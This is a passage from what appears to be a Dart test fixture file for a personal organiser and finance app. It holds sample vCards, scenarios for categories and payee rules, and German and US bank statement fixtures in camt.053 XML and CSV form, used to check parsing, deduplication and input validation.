    about: 'android 2.1',
    text:
        'BEGIN:VCARD\r\n'
        'VERSION:2.1\r\n'
        'N;CHARSET=UTF-8;ENCODING=QUOTED-PRINTABLE:M=C3=BCller;J=C3=BCrgen;;Dr.;\r\n'
        'FN;CHARSET=UTF-8;ENCODING=QUOTED-PRINTABLE:Dr. J=C3=BCrgen M=C3=BCller\r\n'
        'TEL;CELL:+49 171 5550199\r\n'
        'TEL;HOME;VOICE:030 555 12\r\n'
        'TEL;WORK;FAX:030 555 13\r\n'
        'EMAIL;HOME:juergen@example.org\r\n'
        'ADR;HOME;CHARSET=UTF-8;ENCODING=QUOTED-PRINTABLE:;;Hauptstra=C3=9Fe 1=0AHinterh=\r\n'
        'aus;Berlin;;10117;Deutschland\r\n'
        'BDAY:1975-11-02\r\n'
        'NOTE;ENCODING=QUOTED-PRINTABLE:Kennt Anna vom Chor.=0D=0AMag Tee.\r\n'
        'PHOTO;ENCODING=BASE64;JPEG:/9j/2wAE\r\n'
        '  AQL/2Q==\r\n'
        '\r\n'
        'END:VCARD\r\n'
        'BEGIN:VCARD\r\n'
        'VERSION:2.1\r\n'
        'NOTE:nobody\r\n'
        'END:VCARD\r\n',
  ),
  (
    about: 'google 3.0',
    text:
        'BEGIN:VCARD\n'
        'VERSION:3.0\n'
        'FN:Anna Schmidt\n'
        'N:Schmidt;Anna;Maria;;\n'
        'EMAIL;TYPE=INTERNET;TYPE=WORK:anna@rosengarten.example\n'
        'TEL;TYPE=CELL:+49 171 5550123\n'
        'item1.TEL:0171 999\n'
        'item1.X-ABLabel:Handy privat\n'
        r'item2.ADR:;;Lindenweg 4\nc/o Meier;Berlin;;10115;DE'
        '\n'
        r'item2.X-ABLabel:_$!<Home>!$_'
        '\n'
        'ORG:Rosengarten GmbH;Einkauf\n'
        r'TITLE:Gärtnerin\, Leitung'
        '\n'
        r'URL:https\://rosengarten.example'
        '\n'
        'BDAY:--0503\n'
        r'NOTE:Met at the yoga class\nLikes roses'
        '\n'
        'CATEGORIES:myContacts\n'
        'END:VCARD\n',
  ),
  (
    about: 'apple 4.0',
    text:
        'BEGIN:VCARD\r\n'
        'VERSION:4.0\r\n'
        'FN:Ben\r\n'
        'N:;Ben;;;\r\n'
        'BDAY;X-APPLE-OMIT-YEAR=1604:1604-02-29\r\n'
        'TEL;VALUE=uri;TYPE="voice,cell":tel:+49-30-1234\r\n'
        'EMAIL;TYPE=home,work:ben@example.org\r\n'
        'PHOTO:data:image/png;base64,iVBORw0KGgoAAAAA\r\n'
        'NOTE:A very long note that goes on and on so that the line has to be fo\r\n'
        ' lded when it is written again\\, with ümlauts and an emoji \u{1F642} in it.\r\n'
        'END:VCARD\r\n'
        'BEGIN:VCARD\r\n'
        'VERSION:3.0\r\n'
        'ORG:Stadtwerke\r\n'
        'TEL:0800 123\r\n'
        'BDAY:1990-02-30\r\n'
        'PHOTO;VALUE=uri:https://example.org/p.jpg\r\n'
        'END:VCARD\r\n',
  ),
];

/// The vCard files read and written again (obf-1242): each sample's
/// cards and the cards it skipped, and the vCard 3.0 file of its cards;
/// a file in Latin-1 decoded.
Map<String, Object?> _vcards() => {
  'samples': [
    for (final sample in _vcardSamples)
      if (VCards.read(sample.text) case final read)
        {
          'about': sample.about,
          'text': sample.text,
          'cards': [for (final c in read.cards) c.toJson()],
          'skipped': read.skipped,
          'written': VCards.write(read.cards),
        },
  ],
  'latin1': {
    'bytes': base64.encode([0xEF, 0xBB, 0xBF, 0x41]),
    'text': VCards.decode(Uint8List.fromList([0xEF, 0xBB, 0xBF, 0x41])),
    'latinBytes': base64.encode([0x46, 0x4E, 0x3A, 0x4A, 0xFC, 0x72, 0x67]),
    'latinText': VCards.decode(
      Uint8List.fromList([0x46, 0x4E, 0x3A, 0x4A, 0xFC, 0x72, 0x67]),
    ),
  },
};

/// What the `person-cards` scenario read (obf-1242).
final _personCardsReads = <String, Object?>{};

/// The `person-cards` scenario (obf-1242).
void _personCards(Store store) {
  final cards = PersonCards(store);
  final places = Places(store);
  String? areaName(String? id) => id == null ? null : places.areaById(id)?.name;
  final first = cards.add([
    ...VCards.read(_vcardSamples[0].text).cards,
    ...VCards.read(_vcardSamples[1].text).cards,
  ], 'People');
  final zoo = places.addArea('Zoo');
  places.setIcon(zoo.id, PersonNotes.peopleIcon);
  final second = cards.add(
    VCards.read(_vcardSamples[2].text).cards,
    'Personen',
  );
  final none = cards.add(const [], 'Nobody');
  // The first sample again, and its first card with a new email address:
  // matched, not made again (obf-1268, obf-1270).
  final firstName = cards.cardOf(first.persons.first)!.name;
  final again = cards.add([
    ...VCards.read(_vcardSamples[0].text).cards,
    PersonCard(
      name: firstName,
      emails: const [PersonEmail(address: 'again@example.org')],
    ),
  ], 'People');
  final persons = cards.persons();
  final all = [for (final id in persons) ?cards.cardOf(id)];
  _personCardsReads.addAll({
    'first': {'area': areaName(first.areaId), 'made': first.persons.length},
    'second': {'area': areaName(second.areaId), 'made': second.persons.length},
    'none': {'area': none.areaId, 'made': none.persons.length},
    'again': {
      'area': areaName(again.areaId),
      'made': again.persons.length,
      'updated': again.updated.length,
    },
    'areas': {for (final a in places.areas()) a.name: a.icon},
    'peopleArea': cards.peopleArea()?.name,
    'persons': [
      for (final id in persons)
        {
          'card': cards.cardOf(id)?.toJson(),
          'area': areaName(store.current(id, NoteKeys.place)),
          'birthdayRoutines': PersonNotes(store).birthdayRoutines(id).length,
        },
    ],
    'written': VCards.write(all),
  });
}

/// What the `account-categories` scenario read after each of its steps
/// (obf-1246).
final _categoryReads = <Map<String, Object?>>[];

/// The German words of the built-in categories, as the app's ARB has
/// them.
const _germanCategoryWords = {
  AccountKeys.transferCategory: 'Umbuchung',
  AccountCategoryKeys.income: 'Einkommen',
  AccountCategoryKeys.rent: 'Miete',
  AccountCategoryKeys.food: 'Lebensmittel',
  AccountCategoryKeys.transport: 'Verkehr',
  AccountCategoryKeys.health: 'Gesundheit',
  AccountCategoryKeys.insurance: 'Versicherungen',
  AccountCategoryKeys.leisure: 'Freizeit',
  AccountCategoryKeys.shopping: 'Einkäufe',
};

/// The values the `account-categories` scenario asks the name of.
const _categoryProbes = [
  AccountKeys.transferCategory,
  AccountCategoryKeys.food,
  AccountCategoryKeys.income,
  'Pets',
  'Bread',
  'Unknown',
  'oldbrainfix.unknown',
];

/// The payees it asks the rule of.
const _payeeProbes = [
  'REWE ',
  'Rewe',
  'Bakery',
  'Market',
  'Savings',
  'Bus',
  'Shop',
  'Upper',
  'lines',
  '',
];

/// The texts it reads as typed into a Transaction's form and as a name
/// to add.
const _typedProbes = [
  '',
  ' transfer ',
  'oldbrainfix.transfer',
  'Umbuchung',
  'FOOD',
  'lebensmittel',
  'Groceries',
  'pets',
  'Animals',
  'Bread',
  'Garden',
  'oldbrainfix.food',
  'Two\nlines',
];

/// What [store] reads of the person's categories and payee rules
/// (obf-1246).
Map<String, Object?> _categoriesOf(Store store) {
  final categories = AccountCategories(store);
  final list = categories.categories();
  const de = _germanCategoryWords;
  return {
    'categories': [
      for (final c in list) {'value': c.value, 'name': c.name},
    ],
    'names': [for (final c in list) categories.nameOf(c.value)],
    'namesDe': [for (final c in list) categories.nameOf(c.value, shown: de)],
    'nameOf': {for (final v in _categoryProbes) v: categories.nameOf(v)},
    'rules': [
      for (final r in categories.payeeRules())
        {'payee': r.payee, 'category': r.category},
    ],
    'forPayee': {
      for (final p in _payeeProbes) p: categories.categoryForPayee(p),
    },
    'values': {for (final t in _typedProbes) t: categories.categoryValue(t)},
    'valuesDe': {
      for (final t in _typedProbes) t: categories.categoryValue(t, shown: de),
    },
    'mayAdd': {for (final t in _typedProbes) t: categories.mayAdd(t)},
    'mayAddDe': {
      for (final t in _typedProbes) t: categories.mayAdd(t, shown: de),
    },
    'mayRename': {
      for (final t in _typedProbes)
        t: categories.mayRename(AccountCategoryKeys.food, t),
    },
  };
}

/// The `account-categories` scenario (obf-1246).
void _accountCategories(Store store) {
  final categories = AccountCategories(store);
  void read() => _categoryReads.add({
    'entries': store.allEntries().length,
    ..._categoriesOf(store),
  });
  void refused(void Function() action) {
    final before = store.allEntries().length;
    try {
      action();
    } on ArgumentError {
      if (store.allEntries().length == before) return;
    }
    throw StateError('not refused');
  }

  read();
  categories.addCategory('Pets');
  read();
  categories.renameCategory(AccountCategoryKeys.food, ' Groceries ');
  read();
  categories.renameCategory(AccountCategoryKeys.food, 'Food');
  read();
  categories.renameCategory(AccountCategoryKeys.rent, 'Rent');
  read();
  for (final name in [
    '',
    'Two\nlines',
    'oldbrainfix.x',
    'PETS',
    ' TRANSFER ',
  ]) {
    refused(() => categories.addCategory(name));
  }
  refused(
    () => categories.addCategory('umbuchung', shown: _germanCategoryWords),
  );
  refused(
    () => categories.addCategory('Lebensmittel', shown: _germanCategoryWords),
  );
  refused(() => categories.renameCategory(AccountCategoryKeys.food, 'rent'));
  refused(() => categories.renameCategory(AccountCategoryKeys.food, 'Pets'));
  refused(
    () => categories.renameCategory(AccountKeys.transferCategory, 'Moved'),
  );
  read();
  categories.rememberCategory(payee: 'REWE ', category: 'Food');
  read();
  categories.rememberCategory(payee: 'Rewe', category: 'food');
  read();
  categories.rememberCategory(payee: 'Bakery', category: ' Bread ');
  read();
  categories
    ..rememberCategory(payee: 'Market', category: 'FOOD')
    ..rememberCategory(payee: 'Savings', category: 'Transfer');
  read();
  categories.removeCategory(AccountCategoryKeys.food);
  read();
  categories.removePayeeRule('BAKERY');
  read();
  store
    ..append(
      PersonSettingKeys.entity,
      AccountCategoryKeys.categories,
      '[1,{"value":"Pets","name":"Animals"},{"value":"Pets"},'
      '{"value":"oldbrainfix.transfer"},{"value":" "},{"name":"x"},'
      '{"value":"Car","name":""},"x",{"value":"Bread","name":"Loaf"},'
      '{"value":"a\\nb"}]',
    )
    ..append(
      PersonSettingKeys.entity,
      AccountCategoryKeys.payeeRule('Upper'),
      'Pets',
    )
    ..append(
      PersonSettingKeys.entity,
      AccountCategoryKeys.payeeRule('lines'),
      'a\nb',
    );
  read();
  categories.addCategory('Boat');
  read();
  categories.removePayeeRule('Upper');
  read();
}

/// The `account-categories` scenario read again with entries from
/// elsewhere: the writer's second Device, paired as its own, gives Bus
/// the rule of Transport (`desk.jsonl`); Ben's Device, as a modified app
/// would and later, writes a list and the rules of Rewe and Shop
/// (`ben.jsonl`), which count for nothing.
Map<String, Object?> _categoriesForeign(Store writer, Directory out) {
  final desk = Store.inMemory(
    clock: () => DateTime.utc(2026, 1, 2, 9),
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ada');
  final ben = Store.inMemory(
    clock: () => DateTime.utc(2026, 1, 2, 10),
    newKey: () => SigningKey.fromSeed(_restoredSeed),
  )..setLocalSetting('author', 'Ben');
  final reader = Store.inMemory(
    clock: () => DateTime.utc(2026, 1, 3),
    newKey: () => SigningKey.fromSeed(_seed),
  );
  try {
    desk.append(
      PersonSettingKeys.entity,
      AccountCategoryKeys.payeeRule('bus'),
      AccountCategoryKeys.transport,
    );
    ben
      ..append(
        PersonSettingKeys.entity,
        AccountCategoryKeys.categories,
        '[{"value":"Bens"}]',
      )
      ..append(
        PersonSettingKeys.entity,
        AccountCategoryKeys.payeeRule('rewe'),
        'Bens',
      )
      ..append(
        PersonSettingKeys.entity,
        AccountCategoryKeys.payeeRule('shop'),
        'Bens',
      );
    _write(File('${out.path}/desk.jsonl'), _log(desk));
    _write(File('${out.path}/ben.jsonl'), _log(ben));
    for (final e in [
      ...writer.allEntries(),
      ...desk.allEntries(),
      ...ben.allEntries(),
    ]) {
      reader.insert(e);
    }
    reader.rememberDevice(
      PairedDevice(
        id: desk.deviceId,
        name: 'Desk',
        fingerprint: '',
        host: null,
        port: null,
        lastSync: DateTime.utc(2026, 1, 2, 12),
      ),
    );
    return {
      'reads': _categoryReads,
      'desk': desk.deviceId,
      'ben': ben.deviceId,
      'foreign': _categoriesOf(reader),
    };
  } finally {
    desk.close();
    ben.close();
    reader.close();
  }
}

/// A camt.053.001.02 statement of January as a German bank writes it
/// (obf-1247): a card payment with two lines of purpose, two equal
/// coffees on one day without a reference, a salary whose only reference
/// is NOTPROVIDED, a direct debit known by its EndToEndId, a pending
/// entry, a batch booking of two, a card payment in dollars and a credit
/// with only a value date and time.
const _camt02 = r'''<?xml version="1.0" encoding="UTF-8"?>
<Document xmlns="urn:iso:std:iso:20022:tech:xsd:camt.053.001.02" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  <BkToCstmrStmt>
    <GrpHdr>
      <MsgId>STMT-2026-01</MsgId>
      <CreDtTm>2026-02-01T06:00:00</CreDtTm>
    </GrpHdr>
    <Stmt>
      <Id>2026-01</Id>
      <ElctrncSeqNb>1</ElctrncSeqNb>
      <CreDtTm>2026-02-01T06:00:00</CreDtTm>
      <Acct>
        <Id><IBAN>DE02120300000000202051</IBAN></Id>
        <Ccy>EUR</Ccy>
        <Ownr><Nm>Ada Example</Nm></Ownr>
      </Acct>
      <Bal>
        <Tp><CdOrPrtry><Cd>PRCD</Cd></CdOrPrtry></Tp>
        <Amt Ccy="EUR">1000.00</Amt>
        <CdtDbtInd>CRDT</CdtDbtInd>
        <Dt><Dt>2025-12-31</Dt></Dt>
      </Bal>
      <!-- A card payment at the supermarket. -->
      <Ntry>
        <Amt Ccy="EUR">23.45</Amt>
        <CdtDbtInd>DBIT</CdtDbtInd>
        <Sts>BOOK</Sts>
        <BookgDt><Dt>2026-01-03</Dt></BookgDt>
        <ValDt><Dt>2026-01-03</Dt></ValDt>
        <AcctSvcrRef>2026010312345</AcctSvcrRef>
        <BkTxCd><Domn><Cd>PMNT</Cd><Fmly><Cd>CCRD</Cd><SubFmlyCd>POSD</SubFmlyCd></Fmly></Domn></BkTxCd>
        <NtryDtls>
          <TxDtls>
            <Refs><EndToEndId>NOTPROVIDED</EndToEndId></Refs>
            <AmtDtls><TxAmt><Amt Ccy="EUR">23.45</Amt></TxAmt></AmtDtls>
            <RltdPties>
              <Dbtr><Nm>Ada Example</Nm></Dbtr>
              <Cdtr><Nm>REWE Markt GmbH</Nm></Cdtr>
            </RltdPties>
            <RmtInf>
              <Ustrd>Kartenzahlung REWE Sagt Danke</Ustrd>
              <Ustrd>2026-01-03 18:02</Ustrd>
            </RmtInf>
          </TxDtls>
        </NtryDtls>
        <AddtlNtryInf>KARTENZAHLUNG</AddtlNtryInf>
      </Ntry>
      <Ntry>
        <Amt Ccy="EUR">3.20</Amt>
        <CdtDbtInd>DBIT</CdtDbtInd>
        <Sts>BOOK</Sts>
        <BookgDt><Dt>2026-01-05</Dt></BookgDt>
        <NtryDtls><TxDtls><RltdPties><Cdtr><Nm>Café Kranz</Nm></Cdtr></RltdPties></TxDtls></NtryDtls>
      </Ntry>
      <Ntry>
        <Amt Ccy="EUR">3.20</Amt>
        <CdtDbtInd>DBIT</CdtDbtInd>
        <Sts>BOOK</Sts>
        <BookgDt><Dt>2026-01-05</Dt></BookgDt>
        <NtryDtls><TxDtls><RltdPties><Cdtr><Nm>Café Kranz</Nm></Cdtr></RltdPties></TxDtls></NtryDtls>
      </Ntry>
      <Ntry>
        <Amt Ccy="EUR">2500.00</Amt>
        <CdtDbtInd>CRDT</CdtDbtInd>
        <Sts>BOOK</Sts>
        <BookgDt><Dt>2026-01-28</Dt></BookgDt>
        <NtryDtls>
          <TxDtls>
            <Refs><EndToEndId>NOTPROVIDED</EndToEndId></Refs>
            <RltdPties><Dbtr><Nm>Example &amp; Sons GmbH</Nm></Dbtr></RltdPties>
            <RmtInf><Ustrd>Gehalt Januar</Ustrd></RmtInf>
          </TxDtls>
        </NtryDtls>
      </Ntry>
      <Ntry>
        <Amt Ccy="EUR">54.99</Amt>
        <CdtDbtInd>DBIT</CdtDbtInd>
        <Sts>BOOK</Sts>
        <BookgDt><Dt>2026-01-15</Dt></BookgDt>
        <NtryDtls>
          <TxDtls>
            <Refs><MndtId>M-123</MndtId><EndToEndId>E2E-STROM-01</EndToEndId></Refs>
            <RltdPties><Cdtr><Nm>Stadtwerke</Nm></Cdtr></RltdPties>
            <RmtInf><Ustrd>Abschlag Strom
              Januar</Ustrd></RmtInf>
          </TxDtls>
        </NtryDtls>
      </Ntry>
      <Ntry>
        <Amt Ccy="EUR">7.00</Amt>
        <CdtDbtInd>DBIT</CdtDbtInd>
        <Sts>PDNG</Sts>
        <BookgDt><Dt>2026-01-31</Dt></BookgDt>
      </Ntry>
      <Ntry>
        <NtryRef>BATCH-0117</NtryRef>
        <Amt Ccy="EUR">80.00</Amt>
        <CdtDbtInd>DBIT</CdtDbtInd>
        <Sts>BOOK</Sts>
        <BookgDt><Dt>2026-01-17</Dt></BookgDt>
        <NtryDtls>
          <Btch><NbOfTxs>2</NbOfTxs><TtlAmt Ccy="EUR">80.00</TtlAmt></Btch>
          <TxDtls>
            <Refs><EndToEndId>A-1</EndToEndId></Refs>
            <RltdPties><Cdtr><Nm>Sportverein</Nm></Cdtr></RltdPties>
          </TxDtls>
          <TxDtls>
            <Refs><EndToEndId>A-2</EndToEndId></Refs>
            <RltdPties><Cdtr><Nm>Musikschule</Nm></Cdtr></RltdPties>
          </TxDtls>
        </NtryDtls>
        <AddtlNtryInf>SAMMEL-LASTSCHRIFT</AddtlNtryInf>
      </Ntry>
      <Ntry>
        <Amt Ccy="USD">12.00</Amt>
        <CdtDbtInd>DBIT</CdtDbtInd>
        <Sts>BOOK</Sts>
        <BookgDt><Dt>2026-01-20</Dt></BookgDt>
      </Ntry>
      <Ntry>
        <Amt>15</Amt>
        <CdtDbtInd>CRDT</CdtDbtInd>
        <ValDt><DtTm>2026-01-30T23:59:59</DtTm></ValDt>
        <NtryDtls><TxDtls><RltdPties><Dbtr><Nm>  Bea
          Example </Nm></Dbtr></RltdPties></TxDtls></NtryDtls>
      </Ntry>
    </Stmt>
  </BkToCstmrStmt>
</Document>
''';

/// A camt.053.001.08 statement with namespace prefixes, overlapping the
/// one before: the supermarket and one coffee again, then rent with its
/// day as a date and time and its creditor under `Pty`, a pending entry
/// by its `Cd`, a purpose in CDATA, an amount with zeros past the cents
/// and one with more decimals than euros have.
const _camt08 = r'''<?xml version="1.0" encoding="UTF-8"?>
<doc:Document xmlns:doc="urn:iso:std:iso:20022:tech:xsd:camt.053.001.08">
  <doc:BkToCstmrStmt>
    <doc:GrpHdr><doc:MsgId>STMT-2026-02</doc:MsgId></doc:GrpHdr>
    <doc:Stmt>
      <doc:Id>2026-02</doc:Id>
      <doc:Acct><doc:Id><doc:IBAN>DE02120300000000202051</doc:IBAN></doc:Id><doc:Ccy>EUR</doc:Ccy></doc:Acct>
      <doc:Ntry>
        <doc:Amt Ccy="EUR">23.45</doc:Amt>
        <doc:CdtDbtInd>DBIT</doc:CdtDbtInd>
        <doc:Sts><doc:Cd>BOOK</doc:Cd></doc:Sts>
        <doc:BookgDt><doc:Dt>2026-01-03</doc:Dt></doc:BookgDt>
        <doc:AcctSvcrRef>2026010312345</doc:AcctSvcrRef>
        <doc:NtryDtls><doc:TxDtls><doc:RltdPties><doc:Cdtr><doc:Pty><doc:Nm>REWE Markt GmbH</doc:Nm></doc:Pty></doc:Cdtr></doc:RltdPties></doc:TxDtls></doc:NtryDtls>
      </doc:Ntry>
      <doc:Ntry>
        <doc:Amt Ccy="EUR">3.20</doc:Amt>
        <doc:CdtDbtInd>DBIT</doc:CdtDbtInd>
        <doc:Sts><doc:Cd>BOOK</doc:Cd></doc:Sts>
        <doc:BookgDt><doc:Dt>2026-01-05</doc:Dt></doc:BookgDt>
        <doc:NtryDtls><doc:TxDtls><doc:RltdPties><doc:Cdtr><doc:Pty><doc:Nm>Café Kranz</doc:Nm></doc:Pty></doc:Cdtr></doc:RltdPties></doc:TxDtls></doc:NtryDtls>
      </doc:Ntry>
      <doc:Ntry>
        <doc:Amt Ccy="EUR">850.00</doc:Amt>
        <doc:CdtDbtInd>DBIT</doc:CdtDbtInd>
        <doc:Sts><doc:Cd>BOOK</doc:Cd></doc:Sts>
        <doc:BookgDt><doc:DtTm>2026-02-01T09:30:00+01:00</doc:DtTm></doc:BookgDt>
        <doc:AcctSvcrRef>2026020100042</doc:AcctSvcrRef>
        <doc:NtryDtls>
          <doc:TxDtls>
            <doc:Refs><doc:AcctSvcrRef>TX-77</doc:AcctSvcrRef></doc:Refs>
            <doc:RltdPties><doc:Cdtr><doc:Pty><doc:Nm>Hausverwaltung Schmidt</doc:Nm></doc:Pty></doc:Cdtr></doc:RltdPties>
            <doc:RmtInf><doc:Ustrd><![CDATA[Miete <Februar> & Nebenkosten]]></doc:Ustrd></doc:RmtInf>
          </doc:TxDtls>
        </doc:NtryDtls>
      </doc:Ntry>
      <doc:Ntry>
        <doc:Amt Ccy="EUR">19.99</doc:Amt>
        <doc:CdtDbtInd>DBIT</doc:CdtDbtInd>
        <doc:Sts><doc:Cd>PDNG</doc:Cd></doc:Sts>
        <doc:BookgDt><doc:Dt>2026-02-03</doc:Dt></doc:BookgDt>
      </doc:Ntry>
      <doc:Ntry>
        <doc:Amt Ccy="EUR">4.500</doc:Amt>
        <doc:CdtDbtInd>DBIT</doc:CdtDbtInd>
        <doc:Sts><doc:Cd>BOOK</doc:Cd></doc:Sts>
        <doc:BookgDt><doc:Dt>2026-02-04</doc:Dt></doc:BookgDt>
        <doc:NtryRef>N-4</doc:NtryRef>
        <doc:AddtlNtryInf>Parkhaus</doc:AddtlNtryInf>
      </doc:Ntry>
      <doc:Ntry>
        <doc:Amt Ccy="EUR">1.005</doc:Amt>
        <doc:CdtDbtInd>CRDT</doc:CdtDbtInd>
        <doc:Sts><doc:Cd>BOOK</doc:Cd></doc:Sts>
        <doc:BookgDt><doc:Dt>2026-02-05</doc:Dt></doc:BookgDt>
      </doc:Ntry>
    </doc:Stmt>
  </doc:BkToCstmrStmt>
</doc:Document>
''';

/// A Sparkasse CSV of February in UTF-8 with a byte order mark: `;`,
/// every field quoted, two-digit years, decimal commas, a purpose over
/// two lines, an empty row and a row that does not read.
const _sparkasseUtf8 =
    '﻿"Auftragskonto";"Buchungstag";"Valutadatum";"Buchungstext";'
    '"Verwendungszweck";"Beguenstigter/Zahlungspflichtiger";'
    '"Kontonummer/IBAN";"Betrag";"Waehrung";"Info"\r\n'
    '"DE02120300000000202051";"02.02.26";"02.02.26";"KARTENZAHLUNG";'
    '"REWE SAGT DANKE";"REWE Markt GmbH";"";"-41,20";"EUR";'
    '"Umsatz gebucht"\r\n'
    '"DE02120300000000202051";"16.02.26";"16.02.26";"LASTSCHRIFT";'
    '"Abschlag Strom\r\nFebruar";"Stadtwerke";"DE00";"-54,99";"EUR";'
    '"Umsatz gebucht"\r\n'
    '"";"";"";"";"";"";"";"";"";""\r\n'
    '"DE02120300000000202051";"27.02.26";"27.02.26";"GUTSCHRIFT";'
    '"Gehalt Februar";"Example & Sons GmbH";"DE11";"2.500,00";"EUR";'
    '"Umsatz gebucht"\r\n'
    '"DE02120300000000202051";"28.02.26";"28.02.26";"ABSCHLUSS";'
    '"Abschluss";"";"";"siehe Anlage";"EUR";"Umsatz vorgemerkt"\r\n';

/// The same bank's export of the next weeks in Windows-1252, with umlauts
/// and a euro sign, a preamble before its header and fewer columns, read
/// by the names remembered; its first row is there already.
const _sparkasse1252 =
    'Umsätze Girokonto;Zeitraum: 01.02.2026 - 15.03.2026\r\n'
    'Kontostand vom 15.03.2026:;2.345,67 €\r\n'
    '\r\n'
    'Buchungstag;Valutadatum;Verwendungszweck;'
    'Beguenstigter/Zahlungspflichtiger;Betrag;Waehrung\r\n'
    '02.02.2026;02.02.2026;REWE SAGT DANKE;REWE Markt GmbH;-41,20;EUR\r\n'
    '04.03.2026;04.03.2026;Brötchen;Bäckerei Müller;-3,80 €;EUR\r\n'
    '10.03.2026;10.03.2026;Rückzahlung;Bea Example;1.234,5;EUR\r\n';

/// A US bank's CSV: `,`, quoted thousands, slash dates month first, no
/// payee column.
const _usdComma =
    'Date,Description,Amount,Running Bal.\n'
    '01/13/2026,"Grocery Outlet, Inc",-45.10,"1,954.90"\n'
    '01/02/2026,Payroll,"2,000.00","2,000.00"\n'
    '1/20/2026,Rent,"-1,234.56",720.34\n'
    '1/21/2026,Refund,12.5,732.84\n';

/// A tab-separated CSV with slash dates day first, an empty row and a day
/// there is not.
const _tabSlash =
    'Datum\tBetrag\tName\tMemo\n'
    '13/01/2026\t-5,00\tKiosk\tZeitung\n'
    '02/01/2026\t-12,00\tMarkt\t\n'
    '\t\t\t\n'
    '31/02/2026\t-1,00\tNobody\tno such day\n';

/// A short CSV whose header holds some of the names remembered.
const _sparkasseShort =
    'Buchungstag;Betrag;Name\n'
    '05.03.2026;-1,00;Kiosk\n';

/// A DKB CSV of March (obf-1362) in UTF-8 with a byte order mark: a
/// preamble, two name columns, a status with pending rows (one in
/// another case), money in and out, Kundenreferenz and the bank's
/// further columns.
const _dkb =
    '\ufeff"Girokonto";"DE12120300001234567890"\n'
    '""\n'
    '"Kontostand vom 31.03.2026:";"2.345,67 €"\n'
    '""\n'
    '"Buchungsdatum";"Wertstellung";"Status";"Zahlungspflichtige*r";'
    '"Zahlungsempfänger*in";"Verwendungszweck";"Umsatztyp";"IBAN";'
    '"Betrag (€)";"Gläubiger-ID";"Mandatsreferenz";"Kundenreferenz"\n'
    '"31.03.26";"31.03.26";"Vorgemerkt";"Ada Example";"Bäckerei Müller";'
    '"Brötchen";"Ausgang";"DE89370400440532013000";"-3,80";"";"";""\n'
    '"30.03.26";"30.03.26";"Gebucht";"Example & Sons GmbH";"Ada Example";'
    '"Gehalt März";"Eingang";"DE11520513735120710131";"2.500,00";"";"";'
    '"SAL-2026-03"\n'
    '"29.03.26";"29.03.26";"Gebucht";"Ada Example";"Café Kranz";"Kaffee";'
    '"Ausgang";"";"-2,50";"";"";""\n'
    '"29.03.26";"29.03.26";"Gebucht";"Ada Example";"Café Kranz";"Kaffee";'
    '"Ausgang";"";"-2,50";"";"";""\n'
    '"28.03.26";"28.03.26";"Gebucht";"Ada Example";"Stadtwerke";'
    '"Abschlag Strom";"Ausgang";"DE02100500000054540402";"-54,99";'
    '"DE98ZZZ09999999999";"M-4711";"E2E-STROM-03"\n'
    '"27.03.26";"28.03.26";"Gebucht";"Bea Example";"Ada Example";'
    '"Parkplatz April";"Eingang";"DE22100100500123456789";"40,00";"";"";""\n'
    '"26.03.26";"26.03.26";"Gebucht";"Ada Example";"REWE Markt GmbH";'
    '"REWE SAGT DANKE";"Ausgang";"";"-41,20";"";"";""\n'
    '"25.03.26";"";" PENDING ";"Ada Example";"Kino";"";"Ausgang";"";'
    '"-12,00";"";"";""\n';

/// The same bank's next file, overlapping the last: the pending row
/// booked on a later day, three rows there already and a new one.
const _dkbOverlap =
    '"Buchungsdatum";"Wertstellung";"Status";"Zahlungspflichtige*r";'
    '"Zahlungsempfänger*in";"Verwendungszweck";"Umsatztyp";"IBAN";'
    '"Betrag (€)";"Gläubiger-ID";"Mandatsreferenz";"Kundenreferenz"\n'
    '"02.04.26";"02.04.26";"Gebucht";"Ada Example";"Kiosk";"Zeitung";'
    '"Ausgang";"";"-2,00";"";"";""\n'
    '"01.04.26";"01.04.26";"Gebucht";"Ada Example";"Bäckerei Müller";'
    '"Brötchen";"Ausgang";"DE89370400440532013000";"-3,80";"";"";""\n'
    '"30.03.26";"30.03.26";"Gebucht";"Example & Sons GmbH";"Ada Example";'
    '"Gehalt März";"Eingang";"DE11520513735120710131";"2.500,00";"";"";'
    '"SAL-2026-03"\n'
    '"28.03.26";"28.03.26";"Gebucht";"Ada Example";"Stadtwerke";'
    '"Abschlag Strom";"Ausgang";"DE02100500000054540402";"-54,99";'
    '"DE98ZZZ09999999999";"M-4711";"E2E-STROM-03"\n'
    '"27.03.26";"28.03.26";"Gebucht";"Bea Example";"Ada Example";'
    '"Parkplatz April";"Eingang";"DE22100100500123456789";"40,00";"";"";""\n';

/// A camt.053 statement of April whose entries hold the details an
/// import keeps (obf-1362): a direct debit, a credit in the 08 layout,
/// a batch booking and an entry with none.
const _camtDetails = r'''<?xml version="1.0" encoding="UTF-8"?>
<Document xmlns="urn:iso:std:iso:20022:tech:xsd:camt.053.001.02">
  <BkToCstmrStmt>
    <Stmt>
      <Id>2026-04</Id>
      <Acct><Id><IBAN>DE12120300001234567890</IBAN></Id><Ccy>EUR</Ccy></Acct>
      <Ntry>
        <Amt Ccy="EUR">29.99</Amt>
        <CdtDbtInd>DBIT</CdtDbtInd>
        <Sts>BOOK</Sts>
        <BookgDt><Dt>2026-04-03</Dt></BookgDt>
        <ValDt><DtTm>2026-04-04T00:00:00+02:00</DtTm></ValDt>
        <AcctSvcrRef>DD-2026-04-03</AcctSvcrRef>
        <BkTxCd>
          <Domn><Cd>PMNT</Cd><Fmly><Cd>RDDT</Cd><SubFmlyCd>ESDD</SubFmlyCd></Fmly></Domn>
          <Prtry><Cd>NDDT+105+9248</Cd><Issr>DK</Issr></Prtry>
        </BkTxCd>
        <NtryDtls>
          <TxDtls>
            <Refs><EndToEndId>E2E-MOBIL-04</EndToEndId><MndtId>MOBIL-0815</MndtId></Refs>
            <RltdPties>
              <Dbtr><Nm>Ada Example</Nm></Dbtr>
              <DbtrAcct><Id><IBAN>DE12120300001234567890</IBAN></Id></DbtrAcct>
              <Cdtr>
                <Nm>Mobilfunk AG</Nm>
                <Id><PrvtId><Othr><Id>DE12ZZZ00000012345</Id><SchmeNm><Prtry>SEPA</Prtry></SchmeNm></Othr></PrvtId></Id>
              </Cdtr>
              <CdtrAcct><Id><IBAN>DE44500105175407324931</IBAN></Id></CdtrAcct>
            </RltdPties>
            <RmtInf><Ustrd>Rechnung April</Ustrd></RmtInf>
          </TxDtls>
        </NtryDtls>
      </Ntry>
      <Ntry>
        <Amt Ccy="EUR">80.00</Amt>
